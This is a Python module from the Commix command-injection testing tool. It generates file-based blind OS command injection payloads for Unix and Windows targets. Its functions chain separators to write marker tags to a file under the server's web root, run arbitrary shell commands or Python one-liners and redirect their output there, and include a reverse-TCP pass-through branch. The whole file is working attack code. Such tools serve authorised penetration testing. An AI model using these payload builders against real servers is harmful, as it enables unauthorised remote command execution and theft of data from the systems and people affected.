#!/usr/bin/env python
# encoding: UTF-8

"""
This file is part of Commix Project (https://commixproject.com).
Copyright (c) 2014-2027 Anastasios Stasinopoulos (@ancst).

This program is free software: you can redistribute it and/or modify
it under the terms of the GNU General Public License as published by
the Free Software Foundation, either version 3 of the License, or
(at your option) any later version.

For more see the file 'readme/COPYING' for copying permission.
"""

"""
The "file-based" technique on blind OS command injection.
The available "file-based" payloads.
"""

from src.utils import settings
from src.core.controller import checks

"""
The output file, under the server's root directory, with its separators doubled so that a Windows
path survives being read as a Python string literal.
"""
def windows_output_path(OUTPUT_TEXTFILE):
  return (settings.WEB_ROOT + OUTPUT_TEXTFILE).replace("\\", "\\\\")

"""
File-based decision payload (check if host is vulnerable).
"""
def decision(separator, TAG, OUTPUT_TEXTFILE):
  if settings.TARGET_OS == settings.OS.WINDOWS:
    chain = checks.windows_separator(separator)
    if chain is None:
      return ""
    # The marker is read back from the file over HTTP, so writing it is all the payload has to do.
    payload = (chain +
              settings.WIN_FILE_WRITE_OPERATOR + settings.WEB_ROOT + OUTPUT_TEXTFILE +
              settings.SINGLE_WHITESPACE + "'" + TAG + "'" + checks.windows_tail(chain)
              )
  else:
    payload = (separator +
              checks.print_marker(TAG) + settings.FILE_WRITE_OPERATOR + settings.WEB_ROOT + OUTPUT_TEXTFILE
              )

    payload = checks.terminate_payload(payload, separator)

  return payload

"""
Combined multi-tag decision payload for false-positive verification (Unix only).

Written out by one command rather than one per marker. Several of them would be chained on the
separator that proved the injection, and two of those do not run what they join in turn: "&" puts
what precedes it in the background and "|" starts both sides at once, which leaves the write that
truncates the file racing the one that appends to it. The read that follows asks for the markers in
the order they went in, so a race there is read as a target answering every payload the same way -
a real finding thrown out as a false positive. One write cannot come out in the wrong order, and
the markers run together are still read apart, each being looked for in its turn.
"""
def decision_combined(separator, tags, OUTPUT_TEXTFILE):
  payload = (separator + checks.print_marker("".join(tags)) +
            settings.FILE_WRITE_OPERATOR + settings.WEB_ROOT + OUTPUT_TEXTFILE)
  payload = checks.terminate_payload(payload, separator)
  return payload

"""
__Warning__: The alternative shells are still experimental.
"""
def decision_alter_interpreter(separator, TAG, OUTPUT_TEXTFILE):
  if settings.TARGET_OS == settings.OS.WINDOWS:
    chain = checks.windows_separator(separator)
    if chain is None:
      return ""
    payload = (chain +
              settings.WIN_PYTHON_INTERPRETER + " -c \"open('" + windows_output_path(OUTPUT_TEXTFILE) + "','w').write('" + TAG + "')\"" +
              checks.windows_tail(chain)
              )
  else:
    payload = (separator +
              settings.CMD_SUB_PREFIX + settings.LINUX_PYTHON_INTERPRETER + " -c \"f=open('" + settings.WEB_ROOT + OUTPUT_TEXTFILE + "','w')\nf.write('" + TAG + "')\nf.close()\n\"" + settings.CMD_SUB_SUFFIX
               )

    payload = checks.terminate_payload(payload, separator)

  payload = checks.fix_newlines_for_headers(payload, separator)

  return payload

"""
Combined multi-tag decision_alter_interpreter payload for false-positive verification (Unix only).
"""
def decision_combined_alter_interpreter(separator, tags, OUTPUT_TEXTFILE):
  writes = "".join("f.write('" + tag + "')\n" for tag in tags)
  payload = (separator +
            settings.CMD_SUB_PREFIX + settings.LINUX_PYTHON_INTERPRETER + " -c \"f=open('" + settings.WEB_ROOT + OUTPUT_TEXTFILE + "','w')\n" + writes + "f.close()\n\"" + settings.CMD_SUB_SUFFIX
             )

  payload = checks.terminate_payload(payload, separator)

  payload = checks.fix_newlines_for_headers(payload, separator)

  return payload

"""
Execute shell commands on vulnerable host.
"""
def cmd_execution(separator, cmd, OUTPUT_TEXTFILE):
  if settings.TFB_DECIMAL is True:
    payload = (separator + cmd)

  elif settings.TARGET_OS == settings.OS.WINDOWS:
    chain = checks.windows_separator(separator)
    if chain is None:
      return ""
    # The output is read back from the file, so it is redirected there rather than printed.
    payload = (chain +
              cmd + checks.output_redirection(cmd, settings.WEB_ROOT + OUTPUT_TEXTFILE, OUTPUT_TEXTFILE) +
              checks.windows_tail(chain)
              )
  else:
    settings.USER_APPLIED_CMD = cmd
    payload = (separator +
              checks.redirected_cmd(cmd) + settings.FILE_WRITE_OPERATOR + settings.WEB_ROOT + OUTPUT_TEXTFILE
              )

    payload = checks.terminate_payload(payload, separator)

  return payload

"""
__Warning__: The alternative shells are still experimental.
"""
def cmd_execution_alter_interpreter(separator, cmd, OUTPUT_TEXTFILE):
  if settings.TARGET_OS == settings.OS.WINDOWS:
    chain = checks.windows_separator(separator)
    if chain is None:
      return ""
    if settings.REVERSE_TCP:
      payload = (chain + cmd + settings.SINGLE_WHITESPACE
                )
    else:
      payload = (chain +
                settings.WIN_PYTHON_INTERPRETER + " -c \"import os; os.system('" + cmd + settings.FILE_WRITE_OPERATOR + windows_output_path(OUTPUT_TEXTFILE) + "')\"" +
                checks.windows_tail(chain)
                )
  else:
    settings.USER_APPLIED_CMD = cmd
    cmd_exec = checks.substituted_cmd(cmd) + settings.CMD_SUB_SUFFIX
    # Handed to the interpreter as an argument rather than written into the program it is given to
    # run. Written in, the output sat inside a quoted string there, so a quote of its own closed
    # that string early and the interpreter wrote nothing to the file at all - the same shape the
    # tempfile-based technique already uses to write this file, bytes and all.
    payload = (separator +
              settings.LINUX_PYTHON_INTERPRETER + " -c \"import os,sys\nopen('" + settings.WEB_ROOT + OUTPUT_TEXTFILE +
              "','wb').write(os.fsencode(sys.argv[1]))\n\" \"" + cmd_exec + "\""
              )

    payload = checks.terminate_payload(payload, separator)

  payload = checks.fix_newlines_for_headers(payload, separator)

  return payload

# eof
